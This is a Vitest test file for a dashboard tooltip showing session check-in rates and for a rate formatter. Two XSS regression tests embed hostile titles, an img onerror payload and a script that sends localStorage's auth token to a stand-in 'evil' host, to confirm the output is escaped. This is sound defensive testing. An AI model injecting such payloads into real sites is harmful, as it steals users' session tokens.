import { describe, expect, it } from 'vitest'

import type { SessionRateRow } from '@/api/dashboard'

import { formatRate, sessionRateTooltip } from './tooltip'

const row = (over: Partial<SessionRateRow> = {}): SessionRateRow => ({
  session_id: 1,
  title: '周三训练',
  scheduled_at: null,
  created_at: '2026-11-19T00:00:00Z',
  checked_in: 4,
  roster_size: 5,
  rate: 0.8,
  ...over,
})

describe('sessionRateTooltip', () => {
  it('正常数据:包含标题、签到/应到、签到率', () => {
    const html = sessionRateTooltip(row())
    expect(html).toContain('周三训练')
    expect(html).toContain('签到 4 / 应到 5')
    expect(html).toContain('签到率 80.0%')
  })

  it('【XSS 回归】恶意标题不会产生可执行标签', () => {
    const html = sessionRateTooltip(row({ title: '<img src=x onerror=alert(document.domain)>' }))
    // 唯一允许存在的标签是我们自己拼的 <br/>:去掉它们之后,不应再有任何 < 或 >
    const withoutOurBr = html.split('<br/>').join('')
    expect(withoutOurBr).not.toMatch(/[<>]/)
    expect(html).toContain('&lt;img src=x onerror=alert(document.domain)&gt;')
  })

  it('【XSS 回归】闭合标签 + script 载荷同样被中和', () => {
    const evil = '</div><script>fetch("//evil/"+localStorage.acm_token)</script>'
    const html = sessionRateTooltip(row({ title: evil }))
    expect(html.split('<br/>').join('')).not.toMatch(/[<>"]/)
  })

  it('undefined(悬停位置无数据)返回空串而不是抛错', () => {
    expect(sessionRateTooltip(undefined)).toBe('')
  })
})

describe('formatRate', () => {
  it('null → "—"', () => expect(formatRate({ rate: null })).toBe('—'))
  it('0 → 0.0%(与 null 区分:没人来 ≠ 无意义)', () => expect(formatRate({ rate: 0 })).toBe('0.0%'))
  it('超员不截断', () => expect(formatRate({ rate: 4 })).toBe('400.0%'))
  it('1/3 的展示:保留一位小数', () => expect(formatRate({ rate: 1 / 3 })).toBe('33.3%'))
})
